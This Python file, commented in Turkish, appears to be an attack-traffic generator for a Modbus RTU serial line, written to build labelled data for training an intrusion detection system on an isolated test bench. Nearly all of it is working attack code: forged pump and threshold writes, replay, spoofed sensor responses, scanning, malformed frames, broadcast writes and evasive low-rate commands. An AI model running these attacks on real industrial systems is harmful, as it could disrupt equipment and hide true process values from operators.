"""Kablolu saldırı aracı (Pi 4, Waveshare #2). YALNIZ kendi izole test hattımızda kullanılır.

Araç, sahadaki bir saldırganın hatta yapabileceği manipülasyonları üretir ki IDS onları
yakalamayı öğrensin. Gönderdiği her çerçeveyi ve her olayın başını/sonunu loglar; sabah
etiketleme betiği bu logla dinleyici kaydını eşleştirir.

    Tek saldırı:  python -m saldiri.kablolu --port /dev/ttyUSB0 --kayit data/raw/G1 tek C2 --sure 20
    Gece planı:   python -m saldiri.kablolu --port /dev/ttyUSB0 --kayit data/raw/G1 gece --saat 9 --tohum 17
    Kısa oturum:  python -m saldiri.kablolu --port /dev/ttyUSB0 --kayit data/raw/G1 --tohum 11 oturum --tur 3
"""
from __future__ import annotations

import argparse
import json
import math
import random
import threading
import time
from collections import deque
from pathlib import Path

import serial

from ortak import harita as H
from ortak.cozucu import Cerceve, Cozucu
from ortak.modbus_rtu import cerceve_olustur

# Genişletilmiş saldırı kataloğu (16 Aralık, danışman isteği: olabildiğince çok ve çeşitli).
# Üç katman: ağ/protokol (C), fiziksel/sensör (S), gizli/birleşik (X).
#   Ağ:    C1 sel  C2 sahte komut  C3 replay  C4 sahte cevap
#          C5 keşif/tarama  C6 biçimsiz çerçeve  C7 yayın istismarı
#   Fizik: S2 yavaş kayma  S4 ani sıçrama  S5 donuk/takılı  S6 sabit sapma  S7 salınım
#   Gizli: X1 düşük-hızlı gizli komut  X2 eşzamanlı çok noktalı
SALDIRILAR = ["C1", "C2", "C3", "C4", "C5", "C6", "C7",
              "S2", "S4", "S5", "S6", "S7", "X1", "X2"]
# Fiziksel değer saldırıları: --hedef (1=sıcaklık, 2=pompa akımı, 3=tank seviyesi) alır.
HEDEFLI = {"S2", "S4", "S5", "S6", "S7", "X1"}
# Her hedefin fiziksel taban değeri (sahte cevabın etrafında gezineceği nokta).
TABAN = {1: 240, 2: 50, 3: 500}
# Saldırgan CİHAZDAN gelen MASUM trafik (danışman önerisi, 18 Ara): Pi 4 bir mühendislik
# istasyonu gibi meşru okumalar da yapar. Böylece model "Pi 4 = saldırı" diye cihazı
# ezberleyemez; saldırının DAVRANIŞINI öğrenmek zorunda kalır. Etiketi: normal.
MASUM = ["N0"]


def yaz_cmd(adres: int, fc: int, reg: int, deger: int) -> bytes:
    return cerceve_olustur(adres, fc, reg.to_bytes(2, "big") + deger.to_bytes(2, "big"))


def coklu_yaz(adres: int, reg: int, degerler: list[int]) -> bytes:
    """FC16 çoklu kayıt yazma çerçevesi: [reg][adet][bayt][veri...]."""
    n = len(degerler)
    govde = (reg.to_bytes(2, "big") + n.to_bytes(2, "big") + bytes([n * 2])
             + b"".join(d.to_bytes(2, "big") for d in degerler))
    return cerceve_olustur(adres, 16, govde)


class Arac:
    def __init__(self, port: str, kayit: Path, tohum: int | None):
        self.s = serial.Serial(port, H.BAUD, parity=H.PARITE, timeout=0.001)
        kayit.mkdir(parents=True, exist_ok=True)
        self.log = open(kayit / "saldiri_log.jsonl", "a")
        self.r = random.Random(tohum)
        self.gecmis: deque[Cerceve] = deque(maxlen=400)
        self.son_bayt = time.monotonic()
        self.kilit = threading.Lock()
        self._dur = False
        threading.Thread(target=self._dinle, daemon=True).start()

    def _dinle(self) -> None:
        coz = Cozucu()
        while not self._dur:
            try:
                veri, t = self.s.read(256), time.time_ns()
            except (OSError, ValueError):            # port kapatıldı (kapat çağrıldı)
                return
            if veri:
                self.son_bayt = time.monotonic()
            for c in (coz.besle(veri, t) if veri else coz.sessizlik(t)):
                self.gecmis.append(c)

    def kaydet(self, **k) -> None:
        with self.kilit:
            self.log.write(json.dumps({"t_ns": time.time_ns(), **k}, ensure_ascii=False) + "\n")
            self.log.flush()

    def gonder(self, tur: str, ham: bytes) -> None:
        self.kaydet(olay="cerceve", tur=tur, ham=ham.hex())
        self.s.write(ham)

    def sessizligi_bekle(self, bosluk_s: float = 0.045, en_fazla: float = 2.0) -> None:
        """Araya girmeden önce hattın boşalmasını bekle (slave cevabı ~20 ms sonra gelir)."""
        son = time.monotonic() + en_fazla
        while time.monotonic() < son and time.monotonic() - self.son_bayt < bosluk_s:
            time.sleep(0.001)

    # ---- saldırılar: her biri `sure` saniye sürer, log'a baslangic/bitis yazar ----
    def calistir(self, tur: str, sure: float, **p) -> None:
        self.kaydet(olay="baslangic", tur=tur, parametre=p)
        getattr(self, "_" + tur)(sure, **p)
        self.kaydet(olay="bitis", tur=tur)

    def _N0(self, sure: float) -> None:
        """Masum trafik: mühendislik istasyonu gibi AYAR okumaları (FC03 eşik/hız, FC01 pompa
        durumu), sakin tempoda. Bilerek master'ın süreç sorgularının (FC04) kopyası DEĞİL:
        bayt bayt aynı bir okuma, içerikçe tekrar oynatmadan (C3) ayırt edilemez."""
        son = time.monotonic() + sure
        secim = [(1, 3, 0, 1), (2, 3, 0, 1), (2, 1, 0, 1), (3, 3, 0, 1)]   # (adres, fc, reg, adet)
        while time.monotonic() < son:
            adr, fc, reg, adet = self.r.choice(secim)
            self.sessizligi_bekle()
            self.gonder("N0", yaz_cmd(adr, fc, reg, adet))
            time.sleep(self.r.uniform(0.6, 1.8))

    def _C1(self, sure: float) -> None:
        """Sel. 19200 baud'da 8 baytlık istek ~4,6 ms sürer: teorik tavan ~150 çerçeve/s."""
        son, hiz = time.monotonic() + sure, self.r.uniform(50, 140)
        while time.monotonic() < son:
            if self.r.random() < 0.7:
                ham = yaz_cmd(self.r.randint(1, 3), 4, 0, 1)
            else:
                ham = bytes(self.r.randrange(256) for _ in range(8))   # çöp baytlar
            self.gonder("C1", ham)
            time.sleep(1 / hiz)

    def _C2(self, sure: float) -> None:
        """Sahte komut: pompa aç/kapa (bobin), hız/eşik (kayıt), çoklu yazma (FC16)."""
        son = time.monotonic() + sure
        secim = [yaz_cmd(2, 5, 0, H.KAPALI), yaz_cmd(2, 5, 0, H.ACIK),      # bobin FC05
                 yaz_cmd(2, 6, 0, self.r.randrange(0, 101)),                # kayıt FC06 (hız)
                 yaz_cmd(1, 6, 0, self.r.randrange(300, 1000)),            # kayıt FC06 (alarm eşiği)
                 coklu_yaz(1, 0, [self.r.randrange(300, 1000), self.r.randrange(0, 1000)])]  # FC16
        while time.monotonic() < son:
            self.sessizligi_bekle()
            self.gonder("C2", self.r.choice(secim))
            time.sleep(self.r.uniform(0.3, 1.5))

    def _C5(self, sure: float) -> None:
        """Keşif/tarama: adres (1..N) ve fonksiyon kodu süpürerek hattaki cihazları haritalar.

        Gerçek saldırganın ilk adımı: kim cevap veriyor, hangi fonksiyonlar açık?"""
        son, adres = time.monotonic() + sure, 1
        while time.monotonic() < son:
            self.sessizligi_bekle()
            if self.r.random() < 0.7:                 # adres süpürme (FC04 oku)
                self.gonder("C5", yaz_cmd(adres, 4, 0, 1))
                adres = adres + 1 if adres < 16 else 1
            else:                                     # fonksiyon kodu süpürme
                fc = self.r.choice([1, 2, 3, 4])
                self.gonder("C5", cerceve_olustur(self.r.randint(1, 8), fc, b"\x00\x00\x00\x01"))
            time.sleep(self.r.uniform(0.05, 0.25))

    def _C6(self, sure: float) -> None:
        """Biçimsiz çerçeve: geçersiz fonksiyon kodu, bozuk uzunluk, kasten hatalı CRC.

        Protokolü bozarak slave'leri veya ayrıştırıcıları şaşırtmayı dener."""
        son = time.monotonic() + sure
        while time.monotonic() < son:
            self.sessizligi_bekle()
            k, adr = self.r.random(), self.r.randint(1, 3)
            if k < 0.4:                               # geçersiz fonksiyon kodu
                ham = cerceve_olustur(adr, self.r.choice([0x07, 0x41, 0x65, 0x99]), b"\x00\x00")
            elif k < 0.7:                             # geçerli FC ama yanlış uzunluk
                ham = cerceve_olustur(adr, 3, bytes(self.r.randrange(256)
                                                    for _ in range(self.r.choice([1, 3, 9]))))
            else:                                     # son baytı bozarak CRC'yi geçersiz yap
                iyi = yaz_cmd(adr, 4, 0, 1)
                ham = iyi[:-1] + bytes([iyi[-1] ^ 0xFF])
            self.gonder("C6", ham)
            time.sleep(self.r.uniform(0.1, 0.4))

    def _C7(self, sure: float) -> None:
        """Yayın istismarı: adres 0'a (yayın) toplu yazma. Tüm slave'ler sessizce uygular."""
        son = time.monotonic() + sure
        while time.monotonic() < son:
            self.sessizligi_bekle()
            secim = [yaz_cmd(0, 5, 0, H.ACIK), yaz_cmd(0, 5, 0, H.KAPALI),
                     yaz_cmd(0, 6, 0, self.r.randrange(0, 1000)),
                     coklu_yaz(0, 0, [self.r.randrange(0, 1000)])]
            self.gonder("C7", self.r.choice(secim))
            time.sleep(self.r.uniform(0.4, 1.2))

    # ---- fiziksel/sensör saldırıları: gerçek FC04 isteğini görüp sahte cevap basar ----
    def _son_istek_fc4(self, hedef: int) -> Cerceve | None:
        return next((c for c in reversed(self.gecmis)
                     if c.crc_ok and c.yon == "istek" and c.adres == hedef and c.fc == 4), None)

    def _sahte_cevap_fc4(self, tur: str, hedef: int, deger: float) -> None:
        d = max(0, min(65535, int(round(deger))))
        self.gonder(tur, cerceve_olustur(hedef, 4, b"\x02" + d.to_bytes(2, "big")))

    def _S4(self, sure: float, hedef: int = 1) -> None:
        """Ani sıçrama (spike): çoğu zaman normal, ara ara uç/aykırı değer."""
        son, taban = time.monotonic() + sure, TABAN.get(hedef, 300)
        while time.monotonic() < son:
            if self._son_istek_fc4(hedef):
                if self.r.random() < 0.25:
                    deger = self.r.choice([0, 1000, taban * self.r.uniform(3, 6)])
                else:
                    deger = taban + self.r.uniform(-5, 5)
                self._sahte_cevap_fc4("S4", hedef, deger)
            time.sleep(self.r.uniform(0.3, 0.6))

    def _S5(self, sure: float, hedef: int = 1) -> None:
        """Donuk/takılı değer: sensör tek bir değerde donmuş gibi, gerçek değişimi gizler."""
        son, sabit = time.monotonic() + sure, TABAN.get(hedef, 300)
        while time.monotonic() < son:
            if self._son_istek_fc4(hedef):
                self._sahte_cevap_fc4("S5", hedef, sabit)
            time.sleep(0.4)

    def _S6(self, sure: float, hedef: int = 1, offset: float | None = None) -> None:
        """Sabit sapma (bias): gerçek değere sabit bir kayma eklenmiş gibi."""
        son, taban = time.monotonic() + sure, TABAN.get(hedef, 300)
        if offset is None:
            offset = self.r.choice([-80, -50, -30, 30, 50, 80])
        while time.monotonic() < son:
            if self._son_istek_fc4(hedef):
                self._sahte_cevap_fc4("S6", hedef, taban + offset + self.r.uniform(-3, 3))
            time.sleep(0.4)

    def _S7(self, sure: float, hedef: int = 1) -> None:
        """Salınım: sahte cevap taban etrafında sinüs gibi gidip gelir."""
        son, t0, taban = time.monotonic() + sure, time.monotonic(), TABAN.get(hedef, 300)
        genlik, periyot = self.r.uniform(40, 120), self.r.uniform(3, 10)
        while time.monotonic() < son:
            if self._son_istek_fc4(hedef):
                faz = 2 * math.pi * (time.monotonic() - t0) / periyot
                self._sahte_cevap_fc4("S7", hedef, taban + genlik * math.sin(faz))
            time.sleep(0.3)

    # ---- gizli/birleşik ----
    def _X1(self, sure: float, hedef: int = 1) -> None:
        """Düşük-hızlı gizli komut (low-and-slow): uzun aralıklarla tek sahte komut,
        normal trafiğe karışıp eşik tabanlı tespitten kaçmayı dener."""
        son = time.monotonic() + sure
        while time.monotonic() < son:
            bekle = self.r.uniform(8, 20)
            t = time.monotonic()
            while time.monotonic() < t + bekle and time.monotonic() < son:
                time.sleep(0.2)
            if time.monotonic() >= son:
                break
            self.sessizligi_bekle()                   # hedef cihaza tek, seyrek sahte yazma
            self.gonder("X1", yaz_cmd(hedef, 6, 0, self.r.randrange(0, 1000)))

    def _X2(self, sure: float) -> None:
        """Eşzamanlı çok noktalı koordineli saldırı: sahte komut + sahte cevap + replay
        birden çok cihaza aynı pencerede karışık gönderilir."""
        son = time.monotonic() + sure
        while time.monotonic() < son:
            self.sessizligi_bekle()
            k = self.r.random()
            if k < 0.34:
                self.gonder("X2", yaz_cmd(self.r.randint(1, 3), 6, 0, self.r.randrange(0, 1000)))
            elif k < 0.67:
                ist = self._son_istek_fc4(self.r.randint(1, 3))
                if ist:
                    self.gonder("X2", cerceve_olustur(ist.adres, 4,
                                b"\x02" + self.r.randrange(0, 1000).to_bytes(2, "big")))
            else:
                havuz = [c.ham for c in self.gecmis if c.crc_ok and c.yon == "istek"]
                if havuz:
                    self.gonder("X2", self.r.choice(havuz))
            time.sleep(self.r.uniform(0.15, 0.5))

    def _C3(self, sure: float) -> None:
        """Replay: daha önce hatta görülmüş gerçek istekleri rastgele anda tekrar oynat.

        Gerçek replay saldırganı önce dinler: geçmiş boşsa dolana kadar bekler ve
        süre boyunca havuzu tazeler (yeni görülen istekler de oynatılabilir)."""
        son = time.monotonic() + sure
        while time.monotonic() < son:
            havuz = [c.ham for c in self.gecmis if c.crc_ok and c.yon == "istek"]
            if not havuz:                             # henüz yeterince dinlemedi
                time.sleep(0.2)
                continue
            self.sessizligi_bekle()
            self.gonder("C3", self.r.choice(havuz))
            time.sleep(self.r.uniform(0.2, 1.0))

    def _C4(self, sure: float) -> None:
        """Sahte cevap: master isteği görülür görülmez gerçek slave'den önce sahte cevap bas."""
        son = time.monotonic() + sure
        while time.monotonic() < son:
            istek = next((c for c in reversed(self.gecmis)
                          if c.crc_ok and c.yon == "istek" and c.fc == 4), None)
            if istek:
                sahte = round(self.r.uniform(0, 1000))
                self.gonder("C4", cerceve_olustur(istek.adres, 4, b"\x02" + sahte.to_bytes(2, "big")))
            time.sleep(self.r.uniform(0.3, 0.8))

    def _S2(self, sure: float, hedef: int = 1, adim: float = 0.1) -> None:
        """Yavaş değer kayması: fizik sınırları içinde, her adımda küçük sahte cevap sapması."""
        son, kayma = time.monotonic() + sure, 0.0
        while time.monotonic() < son:
            istek = next((c for c in reversed(self.gecmis)
                          if c.crc_ok and c.yon == "istek" and c.adres == hedef and c.fc == 4), None)
            if istek:
                kayma += adim
                deger = max(0, min(1000, round(TABAN.get(hedef, 300) + kayma * 10)))
                self.gonder("S2", cerceve_olustur(hedef, 4, b"\x02" + deger.to_bytes(2, "big")))
            time.sleep(0.5)

    def kapat(self) -> None:
        self._dur = True
        time.sleep(0.05)                             # dinleyici iş parçacığı read'ten çıksın
        self.log.close()
        self.s.close()


def gece_plani(arac: Arac, saat: float, tohum: int | None) -> None:
    """Rastgele ama tekrar üretilebilir gece: saldırılar arasında en az birkaç dk normal trafik."""
    r = random.Random(tohum)
    arac.kaydet(olay="gece_basladi", tohum=tohum, saat=saat)
    bitis = time.monotonic() + saat * 3600
    time.sleep(min(120, saat * 3600 * 0.05))          # açılış referansı
    sureler = {"C1": (10, 30), "C2": (20, 90), "C3": (5, 15), "C4": (10, 40),
               "C5": (10, 30), "C6": (10, 25), "C7": (10, 30),
               "S2": (300, 700), "S4": (60, 180), "S5": (120, 300),
               "S6": (120, 300), "S7": (120, 300), "X1": (300, 700), "X2": (20, 60)}
    while time.monotonic() < bitis:
        tur = r.choice(SALDIRILAR)
        sure = r.uniform(*sureler[tur])
        p = {}
        if tur in HEDEFLI:
            p["hedef"] = r.choice([1, 2, 3])
            if tur == "S2":
                p["adim"] = r.choice([0.05, 0.1, 0.2])
        arac.calistir(tur, min(sure, bitis - time.monotonic()), **p)
        ara = r.uniform(120, 300)                     # normal trafik arası
        if r.random() < 0.5:                          # aranın bir kısmında Pi 4 masum okur
            masum = ara * r.uniform(0.3, 0.7)
            arac.calistir("N0", masum)
            ara -= masum
        time.sleep(ara)
    arac.kaydet(olay="gece_bitti")


# Sıkıştırılmış oturum (gerçek donanımda kısa kayıt): veri_uret.sh'deki turun aynısı.
# Her tur 14 ailenin hepsini + 4 masum (N0) bloğu içerir, ~6 dk sürer. Fiziksel
# saldırıların hedefi turdan tura döner ki her slave hem eğitimde hem testte görülsün.
TUR_PROGRAMI = [("N0", 20, None), ("C1", 10, None), ("C5", 10, None), ("C2", 12, None),
                ("C6", 10, None), ("S4", 26, "h1"), ("C3", 14, None), ("C7", 10, None),
                ("N0", 20, None), ("S6", 26, "h2"), ("C4", 10, None), ("S5", 26, "h1"),
                ("X2", 14, None), ("N0", 20, None), ("S7", 26, "h2"), ("S2", 30, "h1"),
                ("X1", 40, "h2"), ("N0", 20, None)]


def oturum(arac: Arac, tur_sayisi: int, h1: int, h2: int, acilis: float, ara: float) -> None:
    arac.kaydet(olay="oturum_basladi", tur_sayisi=tur_sayisi, h1=h1, h2=h2)
    print(f"açılış referansı {acilis:.0f} s (saldırısız)", flush=True)
    time.sleep(acilis)
    hedefler = [1, 2, 3]
    for t in range(tur_sayisi):
        a = hedefler[(hedefler.index(h1) + t) % 3]       # her turda hedefleri döndür
        b = hedefler[(hedefler.index(h2) + t) % 3]
        for tur, sure, h in TUR_PROGRAMI:
            p = {"hedef": a if h == "h1" else b} if h else {}
            print(f"tur {t + 1}/{tur_sayisi}  {tur:3s} {sure:3.0f} s  {p}", flush=True)
            arac.calistir(tur, sure, **p)
            time.sleep(ara)
    print(f"kapanış referansı {acilis:.0f} s", flush=True)
    time.sleep(acilis)
    arac.kaydet(olay="oturum_bitti")


def main() -> None:
    a = argparse.ArgumentParser()
    a.add_argument("--port", required=True)
    a.add_argument("--kayit", type=Path, required=True)
    a.add_argument("--tohum", type=int)
    alt = a.add_subparsers(dest="komut", required=True)
    t = alt.add_parser("tek", help="tek saldırı")
    t.add_argument("tur", choices=SALDIRILAR + MASUM)
    t.add_argument("--sure", type=float, default=20)
    t.add_argument("--hedef", type=int, default=1)
    g = alt.add_parser("gece", help="gece planı")
    g.add_argument("--saat", type=float, default=9)
    o = alt.add_parser("oturum", help="sıkıştırılmış kayıt oturumu (tüm aileler, ~6 dk/tur)")
    o.add_argument("--tur", type=int, default=3, help="tur sayısı")
    o.add_argument("--h1", type=int, default=1, help="ilk turda S4/S5/S2 hedefi")
    o.add_argument("--h2", type=int, default=3, help="ilk turda S6/S7/X1 hedefi")
    o.add_argument("--acilis", type=float, default=60, help="baştaki/sondaki saldırısız süre (s)")
    o.add_argument("--ara", type=float, default=4, help="saldırılar arası normal trafik (s)")
    p = a.parse_args()

    arac = Arac(p.port, p.kayit, p.tohum)
    print(f"saldiri araci hazir: {p.port} -> {p.kayit/'saldiri_log.jsonl'}", flush=True)
    try:
        if p.komut == "tek":
            kw = {"hedef": p.hedef} if p.tur in HEDEFLI else {}
            arac.calistir(p.tur, p.sure, **kw)
        elif p.komut == "oturum":
            oturum(arac, p.tur, p.h1, p.h2, p.acilis, p.ara)
        else:
            gece_plani(arac, p.saat, p.tohum)
    except KeyboardInterrupt:
        pass
    finally:
        arac.kapat()


if __name__ == "__main__":
    main()
